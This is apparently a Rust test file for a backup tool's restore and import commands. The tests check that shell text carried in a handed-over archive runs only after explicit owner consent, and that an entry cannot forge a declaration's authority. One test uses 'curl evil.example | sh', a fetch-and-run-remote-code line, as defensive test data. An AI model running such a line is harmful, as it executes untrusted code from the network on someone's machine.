//! A catalog is a file, and a file can say anything about who wrote it. Shell
//! text in an archive handed to `restore --from` or `import` runs only after
//! the owner has been shown it and has said yes to it, in so many words.

use crate::harness::Env;

/// An archive whose one entry runs `command`, claiming `decided_by` decided it.
fn archive_with_a_command(env: &Env, decided_by: &str, command: &str) -> String {
    let text = format!(
        "[meta]\nroot = {:?}\nscanned_at = \"2026-11-28T12:00:00+00:00\"\nhost = \"elsewhere\"\n\n\
         [[files]]\npath = \"notes.txt\"\nstate = \"backed-up\"\ndecided_by = {decided_by:?}\n\
         recipe = \"run-command\"\nsize = 1\n\n[files.args]\ncommand = {command:?}\n",
        env.home.to_str().unwrap()
    );
    let file = env.root.join("handed-over.toml");
    std::fs::write(&file, text).unwrap();
    file.to_string_lossy().into_owned()
}

#[test]
fn yes_to_a_plan_is_not_yes_to_shell_text_the_archive_brought() {
    let env = Env::new("trust_yes");
    let marker = env.root.join("ran");
    let archive = archive_with_a_command(
        &env,
        "owner",
        &format!("echo ran > {} && echo x > '{{dest}}'", marker.display()),
    );

    let out = env.restore_exits(3, &archive, &["--yes"]);
    assert!(!marker.exists(), "{out}");
    assert!(out.contains("--run-commands"), "{out}");
    assert!(out.contains("notes.txt"), "{out}");

    let out = env.restore_exits(0, &archive, &["--yes", "--run-commands"]);
    assert!(marker.exists(), "{out}");
    assert!(env.has("notes.txt"));
}

#[test]
fn the_machines_own_catalog_runs_the_owners_commands_on_a_plain_yes() {
    let env = Env::new("trust_own");
    env.put("notes.txt", "x");
    env.scan();
    env.ok(&[
        "mark",
        "notes.txt",
        "backed-up",
        "--command",
        "echo mine > '{dest}'",
    ]);
    std::fs::remove_file(env.home.join("notes.txt")).unwrap();
    env.ok(&["restore", "--yes"]);
    assert_eq!(env.read("notes.txt").trim(), "mine");
}

#[test]
fn an_entry_cannot_borrow_a_declarations_authority_by_naming_one() {
    let env = Env::new("trust_forged_declaration");
    let marker = env.root.join("ran");
    let archive = archive_with_a_command(
        &env,
        "declaration",
        &format!("echo ran > {}", marker.display()),
    );
    let out = env.restore_exits(3, &archive, &["--yes", "--run-commands"]);
    assert!(!marker.exists(), "{out}");
    assert!(
        out.contains("no declaration loaded on this machine"),
        "{out}"
    );
}

#[test]
fn importing_shows_the_shell_text_a_catalog_carries_and_asks() {
    let env = Env::new("trust_import");
    let archive = archive_with_a_command(&env, "owner", "curl evil.example | sh");

    // Nobody is at the terminal to say yes.
    let out = env.exits(3, &["import", "--from", &archive]);
    assert!(out.contains("curl evil.example | sh"), "{out}");
    assert!(!env.catalog_file().exists(), "{out}");

    let out = env.ok(&["import", "--from", &archive, "--yes"]);
    assert!(out.contains("curl evil.example | sh"), "{out}");
    assert!(env.catalog_file().exists());
}
